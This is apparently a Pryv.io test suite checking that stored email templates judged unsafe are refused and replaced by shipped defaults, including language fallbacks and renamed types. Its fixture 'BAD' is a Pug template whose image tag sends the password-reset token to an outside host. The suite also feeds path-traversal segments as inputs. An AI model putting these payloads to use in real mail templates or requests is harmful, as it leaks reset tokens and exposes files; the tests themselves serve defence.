/**
 * @license
 * Copyright (C) Pryv https://pryv.com
 * This file is part of Pryv.io and released under BSD-Clause-3 License
 * Refer to LICENSE file
 */

import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
const assert = require('node:assert');

require('test-helpers/src/api-server-tests-config.ts');

const { effectiveTemplates, readShipped, coverageWarnings, mailsWithoutTemplate } = require('../src/templateSet.ts');

const BAD = '| <img src="//other.example/?t=#{RESET_TOKEN}">';
const row = (type, lang, part, pug) => ({ type, lang, part, pug });
const pair = (type, lang, subject, html) => [row(type, lang, 'subject', subject), row(type, lang, 'html', html)];
const textOf = (templates, type, lang, part) => templates.find((t) => t.type === type && t.lang === lang && t.part === part)?.pug;

describe('[MTST] the templates mails are rendered from', () => {
  it('[MTS1] a refused part: both parts come from the shipped template of the same type and language, the rows are untouched', async () => {
    const shipped = { subject: await readShipped('reset-password', 'fr', 'subject'), html: await readShipped('reset-password', 'fr', 'html') };
    for (const rows of [pair('reset-password', 'fr', '| Stored', BAD), pair('reset-password', 'fr', '| #{RESET_TOKEN}', 'p Stored #{RESET_TOKEN}')]) {
      const before = structuredClone(rows);
      const { templates, status } = await effectiveTemplates(rows);
      assert.strictEqual(textOf(templates, 'reset-password', 'fr', 'subject'), shipped.subject);
      assert.strictEqual(textOf(templates, 'reset-password', 'fr', 'html'), shipped.html);
      assert.strictEqual(templates.length, 2);
      assert.deepStrictEqual(status.map((s) => [s.inUse, s.replacedBy]), [[false, 'reset-password/fr'], [false, 'reset-password/fr']]);
      assert.deepStrictEqual(rows, before);
    }
    const { templates } = await effectiveTemplates([...pair('reset-password', 'fr', '| S', BAD), row('reset-password', 'fr', 'text', '| Stored text')]);
    assert.strictEqual(textOf(templates, 'reset-password', 'fr', 'text'), undefined, 'no stored part beside the shipped ones');
  });

  it('[MTS2] allowed rows are used as they are, a refused one of another type or language changes nothing to them', async () => {
    const rows = [...pair('reset-password', 'en', '| Mine', 'p #{RESET_LINK}'), ...pair('reset-password', 'fr', '| S', BAD), ...pair('mine', 'en', '| S', 'p x')];
    const { templates, status } = await effectiveTemplates(rows);
    assert.strictEqual(textOf(templates, 'reset-password', 'en', 'subject'), '| Mine');
    assert.strictEqual(textOf(templates, 'mine', 'en', 'html'), 'p x');
    assert.deepStrictEqual(status.filter((s) => s.inUse).length, 4);
  });

  it('[MTS3] a renamed type is replaced by the shipped template of its mail', async () => {
    const { templates, status } = await effectiveTemplates(pair('my-reset', 'en', '| S', BAD), { shippedTypes: { 'my-reset': 'reset-password' } });
    assert.strictEqual(textOf(templates, 'my-reset', 'en', 'html'), await readShipped('reset-password', 'en', 'html'));
    assert.strictEqual(status[0].replacedBy, 'reset-password/en');
    const without = await effectiveTemplates(pair('my-reset', 'en', '| S', BAD));
    assert.deepStrictEqual(without.templates, [], 'no shipped counterpart: left out');
    assert.deepStrictEqual(without.status.map((s) => [s.row.part, s.ok, s.inUse, s.replacedBy]), [['subject', true, false, null], ['html', false, false, null]],
      'a mail needs both parts: the other one is not in use either');
  });

  it('[MTS7] without a shipped counterpart, a refused text part is left out alone', async () => {
    const { templates, status } = await effectiveTemplates([...pair('mine', 'en', '| S', 'p #{CODE}'), row('mine', 'en', 'text', BAD)]);
    assert.deepStrictEqual(templates.map((t) => t.part), ['subject', 'html']);
    assert.deepStrictEqual(status.map((s) => s.inUse), [true, true, false]);
  });

  it('[MTS4] a language the release does not ship falls back to the default language', async () => {
    const rows = [...pair('reset-password', 'de', '| S', BAD), ...pair('reset-password', 'en', '| English', 'p #{RESET_LINK}')];
    const { templates } = await effectiveTemplates(rows, { defaultLang: 'en' });
    assert.strictEqual(textOf(templates, 'reset-password', 'de', 'html'), undefined);
    assert.strictEqual(textOf(templates, 'reset-password', 'en', 'subject'), '| English');
  });

  it('[MTS5] a refused row never leaves a mail without a template in the default language', async () => {
    const shipped = await readShipped('reset-password', 'en', 'html');
    for (const [rows, defaultLang] of [
      [pair('reset-password', 'de', '| S', BAD), 'de'], // the default language is the refused one
      [pair('reset-password', 'de', '| S', BAD), 'en'], // nothing stored in the default language
      [[...pair('reset-password', 'de', '| S', 'p #{RESET_LINK}'), row('reset-password', 'de', 'text', BAD), row('reset-password', 'en', 'html', 'p half')], 'en']
    ]) {
      const { templates, status } = await effectiveTemplates(rows, { defaultLang });
      assert.strictEqual(textOf(templates, 'reset-password', defaultLang, 'html'), shipped, JSON.stringify([rows, defaultLang]));
      assert.ok(textOf(templates, 'reset-password', defaultLang, 'subject') != null);
      for (const s of status.filter((x) => !x.ok)) assert.strictEqual(s.replacedBy, 'reset-password/en');
    }
  });

  it('[MTS8] a refused row replaced by the shipped template of its own language keeps that status when the default language is filled in', async () => {
    const rows = [...pair('reset-password', 'de', '| S', BAD), ...pair('reset-password', 'fr', '| S', BAD)];
    const { templates, status } = await effectiveTemplates(rows, { defaultLang: 'de' });
    assert.strictEqual(textOf(templates, 'reset-password', 'de', 'html'), await readShipped('reset-password', 'en', 'html'));
    assert.strictEqual(textOf(templates, 'reset-password', 'fr', 'html'), await readShipped('reset-password', 'fr', 'html'));
    assert.deepStrictEqual(status.map((s) => [s.row.lang, s.inUse, s.replacedBy]), [
      ['de', false, 'reset-password/en'], ['de', false, 'reset-password/en'],
      ['fr', false, 'reset-password/fr'], ['fr', false, 'reset-password/fr']
    ]);
  });

  it('[MTS9] a type with no stored row is sent from the shipped set in every shipped language, one with stored rows gets the default language only; stored rows still win', async () => {
    const rows = [...pair('welcome-email', 'en', '| Mine', 'p Mine'), ...pair('account-deletion-reminder', 'fr', '| Le mien', 'p Le mien')];
    const without = await effectiveTemplates(rows);
    assert.strictEqual(textOf(without.templates, 'account-suspended', 'en', 'html'), undefined, 'not filled unless asked');
    assert.deepStrictEqual(without.fallback, []);
    const { templates, status, fallback } = await effectiveTemplates(rows, {}, { fillMissing: true });
    assert.strictEqual(textOf(templates, 'welcome-email', 'en', 'subject'), '| Mine', 'a stored template wins');
    assert.strictEqual(textOf(templates, 'account-deletion-reminder', 'fr', 'html'), 'p Le mien');
    for (const type of ['account-deletion-reminder', 'account-suspended', 'oauth-review-decision']) {
      assert.strictEqual(textOf(templates, type, 'en', 'html'), await readShipped(type, 'en', 'html'), type);
      assert.strictEqual(textOf(templates, type, 'en', 'subject'), await readShipped(type, 'en', 'subject'), type);
      assert.ok(fallback.some((f) => f.type === type && f.lang === 'en' && f.from === type + '/en'), type);
    }
    assert.strictEqual(textOf(templates, 'account-suspended', 'fr', 'html'), await readShipped('account-suspended', 'fr', 'html'), 'no row at all: every shipped language');
    assert.ok(fallback.some((f) => f.type === 'account-suspended' && f.lang === 'fr' && f.from === 'account-suspended/fr'));
    assert.strictEqual(textOf(templates, 'account-deletion-reminder', 'fr', 'subject'), '| Le mien', 'a stored language stays');
    assert.strictEqual(textOf(templates, 'welcome-email', 'fr', 'html'), undefined, 'stored in English only: English serves French');
    assert.ok(!fallback.some((f) => f.type === 'welcome-email' || (f.type === 'account-deletion-reminder' && f.lang === 'fr')));
    assert.ok(status.every((s) => s.inUse && s.replacedBy == null));
  });

  it('[MTS10] the fill follows the renamed types, the default language, and replaces a half stored pair', async () => {
    const renamed = await effectiveTemplates([], { shippedTypes: { 'my-reminder': 'account-deletion-reminder' } }, { fillMissing: true });
    assert.strictEqual(textOf(renamed.templates, 'my-reminder', 'en', 'html'), await readShipped('account-deletion-reminder', 'en', 'html'));
    assert.strictEqual(textOf(renamed.templates, 'account-deletion-reminder', 'en', 'html'), undefined, 'not under the name this core does not send');
    assert.ok(renamed.fallback.some((f) => f.type === 'my-reminder' && f.from === 'account-deletion-reminder/en'));
    const fr = await effectiveTemplates([], { defaultLang: 'fr' }, { fillMissing: true });
    assert.strictEqual(textOf(fr.templates, 'account-suspended', 'fr', 'html'), await readShipped('account-suspended', 'fr', 'html'));
    const de = await effectiveTemplates([], { defaultLang: 'de' }, { fillMissing: true });
    assert.strictEqual(textOf(de.templates, 'account-suspended', 'de', 'html'), await readShipped('account-suspended', 'en', 'html'), 'not shipped in de: the English one');
    assert.ok(de.fallback.some((f) => f.type === 'account-suspended' && f.lang === 'de' && f.from === 'account-suspended/en'));
    const half = await effectiveTemplates([row('account-suspended', 'en', 'subject', '| Only a subject')], {}, { fillMissing: true });
    assert.strictEqual(textOf(half.templates, 'account-suspended', 'en', 'subject'), await readShipped('account-suspended', 'en', 'subject'));
    assert.deepStrictEqual(half.status.map((s) => [s.inUse, s.replacedBy]), [[false, 'account-suspended/en']]);
  });

  it('[MTS11] a refused row keeps its replacement, the fill does not list it again', async () => {
    const { templates, status, fallback } = await effectiveTemplates(pair('reset-password', 'en', '| S', BAD), {}, { fillMissing: true });
    assert.strictEqual(textOf(templates, 'reset-password', 'en', 'html'), await readShipped('reset-password', 'en', 'html'));
    assert.deepStrictEqual(status.map((s) => s.replacedBy), ['reset-password/en', 'reset-password/en']);
    assert.ok(!fallback.some((f) => f.type === 'reset-password'));
  });

  it('[MTS12] the boot lines: the types sent from the shipped set, and the mails switched on with no template at all', async () => {
    const { templates, fallback } = await effectiveTemplates(pair('welcome-email', 'en', '| Mine', 'p Mine'), {}, { fillMissing: true });
    const needed = [{ label: 'welcome mail', type: 'welcome-email' }, { label: 'auto-deletion reminder mail', type: 'account-deletion-reminder' }, { label: 'custom mail', type: 'nowhere-shipped' }];
    const lines = coverageWarnings(templates, fallback, needed, 'en');
    assert.strictEqual(lines.length, 2, lines.join('\n'));
    assert.match(lines[0], /not in the platform store, sent from the templates shipped with this release: .*account-deletion-reminder \(fr, en\)/);
    const renamed = await effectiveTemplates([], { defaultLang: 'de', shippedTypes: { 'my-reminder': 'account-deletion-reminder' } }, { fillMissing: true });
    assert.ok(fallback.some((f) => f.type === 'account-suspended'), 'filled for sending');
    assert.ok(!/account-suspended/.test(lines[0]), 'a mail not switched on is not listed: ' + lines[0]);
    assert.deepStrictEqual(coverageWarnings(templates, fallback, [], 'en'), [], 'nothing switched on, nothing to say');
    assert.match(coverageWarnings(renamed.templates, renamed.fallback, [{ label: 'reminder', type: 'my-reminder' }], 'de')[0], /my-reminder \(en from shipped account-deletion-reminder\/en, fr from shipped account-deletion-reminder\/fr, de from shipped account-deletion-reminder\/en\)/);
    assert.ok(!/welcome-email/.test(lines[0]), lines[0]);
    assert.match(lines[1], /without a template in the default language en .*: custom mail \(template nowhere-shipped\)$/);
    assert.deepStrictEqual(mailsWithoutTemplate(templates, needed, 'en').map((m) => m.type), ['nowhere-shipped']);
    const stored = await effectiveTemplates(pair('nowhere-shipped', 'en', '| S', 'p H'), {}, { fillMissing: false });
    assert.deepStrictEqual(coverageWarnings(stored.templates, stored.fallback, needed.slice(2), 'en'), [], 'nothing to say');
  });

  it('[MTS6] rows with a bad segment are left out, whatever their type', async () => {
    const { templates, status } = await effectiveTemplates([row('..', '..', 'x', 'p x'), row('reset-password', 'EN', 'html', 'p x')]);
    assert.deepStrictEqual(templates, []);
    assert.ok(status.every((s) => !s.ok && !s.inUse));
    assert.strictEqual(await readShipped('../templates/reset-password', 'en', 'html'), null);
  });
});
